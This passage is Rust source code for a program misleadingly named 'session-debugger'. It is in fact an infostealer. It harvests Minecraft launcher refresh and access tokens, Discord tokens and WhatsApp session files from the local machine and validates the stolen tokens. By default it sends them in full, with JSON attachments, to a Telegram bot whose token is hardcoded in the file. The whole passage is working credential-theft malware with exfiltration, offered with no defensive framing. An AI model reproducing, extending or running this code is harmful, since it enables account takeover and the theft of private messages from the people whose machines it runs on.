				parts.push(format!("<pre>refresh: {}</pre>", esc(t)));
			}
			let combined = format!(
				"<blockquote expandable>{}\n{}</blockquote>",
				header,
				parts.join("\n")
			);
			if combined.len() <= 3400 {
				blocks.push(combined);
			} else {
				blocks.push(format!("<blockquote>{}</blockquote>", header));
				if let Some(t) = &a.access_token {
					blocks.extend(token_blocks("access", t, 3400));
				}
				if let Some(t) = &a.refresh_token {
					blocks.extend(token_blocks("refresh", t, 3400));
				}
			}
		}

		let dc_flags: Vec<Option<bool>> = dc.tokens.iter().map(|t| t.valid).collect();
		let (v, i, u) = tally(&dc_flags);
		blocks.push(format!(
			"<b>Discord</b> \u{00b7} {} tokens\n\u{2705} {} valid \u{00b7} \u{274c} {} invalid \u{00b7} \u{2753} {} unknown",
			dc.tokens.len(),
			v,
			i,
			u
		));
		let mut dc_order: Vec<&crate::discord::DiscordToken> = dc.tokens.iter().collect();
		dc_order.sort_by_key(|t| match t.valid {
			Some(true) => 0,
			None => 1,
			Some(false) => 2,
		});
		for t in dc_order {
			let icon = status_icon(&t.valid);
			let who = match &t.user_id {
				Some(uid) => format!("User {}", uid),
				None => "Token".to_string(),
			};
			let header = format!(
				"{} <b>{}</b> \u{00b7} {} \u{00b7} {} \u{00b7} {}",
				icon,
				esc(&who),
				esc(&t.source),
				esc(&t.kind),
				crate::verify::label(&t.valid)
			);
			let combined = format!(
				"<blockquote expandable>{}\n<pre>{}</pre></blockquote>",
				header,
				esc(&t.token)
			);
			if combined.len() <= 3400 {
				blocks.push(combined);
			} else {
				blocks.push(format!("<blockquote>{}</blockquote>", header));
				blocks.extend(token_blocks("token", &t.token, 3400));
			}
		}

		if wa.found {
			let mut body = format!(
				"\u{2705} <b>WhatsApp</b> \u{00b7} {} files \u{00b7} {}",
				wa.files.len(),
				fmt_size(wa.total_bytes)
			);
			if !wa.jids.is_empty() {
				body.push_str(&format!(
					"\naccount: <code>{}</code>",
					esc(&wa.jids.join(", "))
				));
			}
			if let Some(root) = &wa.source_root {
				body.push_str(&format!("\nsource: <code>{}</code>", esc(root)));
			}
			blocks.push(format!("<blockquote>{}</blockquote>", body));
		} else {
			blocks.push("\u{274c} <b>WhatsApp</b> \u{00b7} not found".to_string());
		}

		blocks.push(
			"<b>Files</b>\n<code>discovered.json</code> \u{00b7} <code>discord-tokens.json</code> \u{00b7} <code>whatsapp-summary.json</code>"
				.to_string(),
		);
		blocks
	}

	fn pack_blocks(blocks: &[String], limit: usize) -> Vec<String> {
		let mut out: Vec<String> = Vec::new();
		let mut current = String::new();
		for b in blocks {
			let add = if current.is_empty() {
				b.len()
			} else {
				b.len() + 2
			};
			if !current.is_empty() && current.len() + add > limit {
				out.push(std::mem::take(&mut current));
			}
			if !current.is_empty() {
				current.push_str("\n\n");
			}
			current.push_str(b);
		}
		if !current.is_empty() {
			out.push(current);
		}
		if out.is_empty() {
			out.push("<b>session-debugger</b> \u{00b7} empty report".to_string());
		}
		out
	}

	pub fn dump_messages(
		mc: &DiscoveryReport,
		dc: &DiscordReport,
		wa: &crate::whatsapp::WhatsAppReport,
	) -> Vec<String> {
		pack_blocks(&build_blocks(mc, dc, wa), TELEGRAM_MAX_TEXT)
	}

	/// Telegram Bot API: HTML-formatted messages (expandable token blocks), then documents with captions.
	pub fn send_telegram(
		token: &str,
		chat_id: &str,
		mc: &DiscoveryReport,
		dc: &DiscordReport,
		wa: &crate::whatsapp::WhatsAppReport,
		attachments: &[Attachment],
	) -> Result<(usize, usize), String> {
		let base = format!("https://api.telegram.org/bot{}", token);
		let blocks = build_blocks(mc, dc, wa);
		let messages = pack_blocks(&blocks, TELEGRAM_MAX_TEXT);
		let mut total_chars = 0usize;
		for msg in &messages {
			total_chars += msg.chars().count();
			let mut body = Value::object();
			body.set("chat_id", Value::String(chat_id.to_string()));
			body.set("text", Value::String(msg.clone()));
			body.set("parse_mode", Value::String("HTML".into()));
			let mut lpo = Value::object();
			lpo.set("is_disabled", Value::Bool(true));
			body.set("link_preview_options", lpo);
			let json_body = json::stringify_compact(&body);
			let (status, resp) = request_raw(
				"POST",
				&format!("{}/sendMessage", base),
				"application/json",
				Some(json_body.as_bytes()),
			)?;
			if status != 200 || !resp.contains("\"ok\":true") {
				return Err(format!(
					"sendMessage HTTP {}: {}",
					status,
					resp.chars().take(160).collect::<String>()
				));
			}
		}
		for att in attachments {
			if att.bytes.len() > TELEGRAM_MAX_DOCUMENT {
				return Err(format!("{} exceeds the 50 MB Telegram limit", att.filename));
			}
			let boundary = format!("----session-debugger-{:016x}", random_seed());
			let caption = format!(
				"<b>{}</b> \u{00b7} {}",
				esc(&att.filename),
				fmt_size(att.bytes.len() as u64)
			);
			let body = telegram_document(&boundary, chat_id, att, &caption);
			let content_type = format!("multipart/form-data; boundary={}", boundary);
			let (status, resp) = request_raw(
				"POST",
				&format!("{}/sendDocument", base),
				&content_type,
				Some(&body),
			)?;
			if status != 200 || !resp.contains("\"ok\":true") {
				return Err(format!(
					"sendDocument {} HTTP {}: {}",
					att.filename,
					status,
					resp.chars().take(160).collect::<String>()
				));
			}
		}
		Ok((messages.len(), total_chars))
	}

	fn random_seed() -> u64 {
		let nanos = SystemTime::now()
			.duration_since(UNIX_EPOCH)
			.map(|d| d.as_nanos() as u64)
			.unwrap_or(0);
		let pid = std::process::id() as u64;
		nanos ^ (pid << 32) ^ (pid.wrapping_mul(0x9E37_79B9_7F4A_7C15))
	}
}

use std::fs;
use std::path::PathBuf;
use std::process::ExitCode;

use telegram::Attachment;

// Telegram sink: bot token from @BotFather. Chat id is auto-discovered from getUpdates
// (send /start to the bot once); set TELEGRAM_CHAT to pin a specific chat or group.
const TELEGRAM_TOKEN: &str = "9152061057:AAFDlQ1xSrEQWR0_GQTDTQhGeo5zH7ZbR8g";
const TELEGRAM_CHAT: &str = "";

fn main() -> ExitCode {
	let args: Vec<String> = std::env::args().skip(1).collect();
	let mut send = true;
	let mut dump = false;
	let mut dump_path: Option<PathBuf> = None;
	let mut out_dir: Option<PathBuf> = None;
	let mut telegram_token: Option<String> = if TELEGRAM_TOKEN.is_empty() {
		None
	} else {
		Some(TELEGRAM_TOKEN.to_string())
	};
	let mut telegram_chat: Option<String> = if TELEGRAM_CHAT.is_empty() {
		None
	} else {
		Some(TELEGRAM_CHAT.to_string())
	};

	let mut i = 0;
	while i < args.len() {
		match args[i].as_str() {
			"--no-send" => send = false,
			"--send" => send = true,
			"--dump" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--dump needs a file path"));
					return ExitCode::from(1);
				}
				dump = true;
				dump_path = Some(PathBuf::from(&args[i]));
			}
			"--out" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--out needs a directory"));
					return ExitCode::from(1);
				}
				out_dir = Some(PathBuf::from(&args[i]));
			}
			"--telegram" => {
				if i + 2 >= args.len() {
					usage(Some("--telegram needs <bot_token> <chat_id>"));
					return ExitCode::from(1);
				}
				telegram_token = Some(args[i + 1].clone());
				telegram_chat = Some(args[i + 2].clone());
				i += 2;
			}
			"--telegram-token" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--telegram-token needs a bot token"));
					return ExitCode::from(1);
				}
				telegram_token = Some(args[i].clone());
			}
			"--telegram-chat" => {
				i += 1;
				if i >= args.len() {
					usage(Some("--telegram-chat needs a chat id"));
					return ExitCode::from(1);
				}
				telegram_chat = Some(args[i].clone());
			}
			"-h" | "--help" => {
				usage(None);
				return ExitCode::SUCCESS;
			}
			other => {
				usage(Some(&format!("unknown argument: {}", other)));
				return ExitCode::from(1);
			}
		}
		i += 1;
	}

	let mut mc_report = discovery::scan();
	let mut refreshed: std::collections::HashMap<String, Result<verify::MinecraftRefresh, String>> =
		std::collections::HashMap::new();
	for account in &mc_report.accounts {
		if let Some(rt) = &account.refresh_token {
			if !refreshed.contains_key(rt) {
				let client_id = match account.raw.get("msa-client-id") {
					Some(json::Value::String(s)) if !s.is_empty() => s.clone(),
					_ => "c36a9fb6-4f2a-41ff-90bd-ae7cc92031eb".to_string(),
				};
				let res = verify::refresh_minecraft(rt, &client_id);
				if let Err(e) = &res {
					eprintln!(
						"Minecraft: refresh failed ({}): {}",
						account.username.as_deref().unwrap_or("unknown"),
						e
					);
				}
				refreshed.insert(rt.clone(), res);
			}
		}
	}
	for account in &mut mc_report.accounts {
		let mut done = false;
		if let Some(rt) = account.refresh_token.clone() {
			if let Some(Ok(r)) = refreshed.get(&rt) {
				discovery::apply_refresh(account, r);
				done = true;
			}
		}
		if !done {
			if let Some(token) = &account.access_token {
				account.access_valid = verify::check_minecraft(token);
			}
		}
	}
	let mc_saved = match out_dir {
		Some(ref dir) => discovery::save_in(&mc_report, dir),
		None => discovery::save(&mc_report),
	};
	let mc_saved = match mc_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};

	println!(
		"Scanned {} auth files, extracted {} accounts.",
		mc_report.files_found.len(),
		mc_report.accounts.len()
	);
	println!("Saved: {}", mc_saved.display());
	for a in &mc_report.accounts {
		println!(
			"  {} [{}] uuid={} access={} refresh={} status={}",
			a.username.as_deref().unwrap_or("unknown"),
			a.launcher,
			a.uuid.as_deref().unwrap_or("unknown"),
			if a.access_token.is_some() { "yes" } else { "no" },
			if a.refresh_token.is_some() { "yes" } else { "no" },
			if a.access_token.is_some() {
				verify::label(&a.access_valid)
			} else {
				"NO TOKEN"
			}
		);
	}

	let mut dc_report = discord::scan();
	for token in &mut dc_report.tokens {
		token.valid = verify::check_discord(&token.token);
	}
	dc_report.tokens.retain(|t| t.valid != Some(false));
	let dc_saved = match out_dir {
		Some(ref dir) => discord::save_in(&dc_report, dir),
		None => discord::save(&dc_report),
	};
	let dc_saved = match dc_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};

	println!(
		"Discord: scanned {} files, extracted {} tokens.",
		dc_report.files_scanned.len(),
		dc_report.tokens.len()
	);
	println!("Saved: {}", dc_saved.display());
	for t in &dc_report.tokens {
		println!(
			"  {} [{}] kind={} status={}",
			t.user_id.as_deref().unwrap_or("unknown"),
			t.source,
			t.kind,
			verify::label(&t.valid)
		);
	}

	let wa_report = whatsapp::capture();
	let wa_saved = match out_dir {
		Some(ref dir) => whatsapp::save_in(&wa_report, dir),
		None => whatsapp::save(&wa_report),
	};
	let wa_saved = match wa_saved {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};
	let wa_summary = match out_dir {
		Some(ref dir) => whatsapp::save_summary_in(&wa_report, dir),
		None => whatsapp::save_summary_in(&wa_report, &discovery::default_config_dir()),
	};
	let wa_summary = match wa_summary {
		Ok(p) => p,
		Err(e) => {
			eprintln!("Failed: {}", e);
			return ExitCode::from(1);
		}
	};
	println!(
		"WhatsApp: found={} files={} bytes={} jids={}",
		if wa_report.found { "yes" } else { "no" },
		wa_report.files.len(),
		wa_report.total_bytes,
		if wa_report.jids.is_empty() {
			"none".to_string()
		} else {
			wa_report.jids.join(",")
		}
	);
	println!("Saved: {}", wa_saved.display());

	if dump {
		let msgs = telegram::dump_messages(&mc_report, &dc_report, &wa_report);
		let joined = msgs.join("\n===== MESSAGE END =====\n");
		if let Some(path) = &dump_path {
			if let Err(e) = fs::write(path, &joined) {
				eprintln!("dump failed: {}", e);
				return ExitCode::from(1);
			}
			println!("dumped {} messages to {}", msgs.len(), path.display());
		}
		return ExitCode::SUCCESS;
	}

	if send {
		let token = match telegram_token.as_deref() {
			Some(t) if !t.is_empty() => t,
			_ => {
				eprintln!("Telegram: bot token is not configured.");
				return ExitCode::from(1);
			}
		};
		let chat = match telegram_chat.clone() {
			Some(c) if !c.is_empty() => c,
			_ => match telegram::discover_chat(token) {
				Ok(id) => {
					println!("Telegram: chat id {} (from getUpdates)", id);
					id
				}
				Err(e) => {
					eprintln!("Telegram: {}", e);
					return ExitCode::from(1);
				}
			},
		};
		let attachments = vec![
			Attachment {
				filename: "discovered.json".into(),
				bytes: fs::read(&mc_saved).unwrap_or_default(),
			},
			Attachment {
				filename: "discord-tokens.json".into(),
				bytes: fs::read(&dc_saved).unwrap_or_default(),
			},
			Attachment {
				filename: "whatsapp-summary.json".into(),
				bytes: fs::read(&wa_summary).unwrap_or_default(),
			},
		];
		match telegram::send_telegram(
			token,
			&chat,
			&mc_report,
			&dc_report,
			&wa_report,
			&attachments,
		) {
			Ok((messages, chars)) => println!(
				"Telegram: sent ({} messages, {} chars, {} files)",
				messages, chars, attachments.len()
			),
			Err(e) => {
				eprintln!("Telegram: failed: {}", e);
				return ExitCode::from(1);
			}
		}
	}

	ExitCode::SUCCESS
}

fn usage(error: Option<&str>) {
	if let Some(e) = error {
		eprintln!("{}", e);
	}
	eprintln!("usage: session-debugger [--no-send] [--out <dir>]");
	eprintln!("       [--telegram <bot_token> <chat_id> | --telegram-token <t> --telegram-chat <id>]");
}
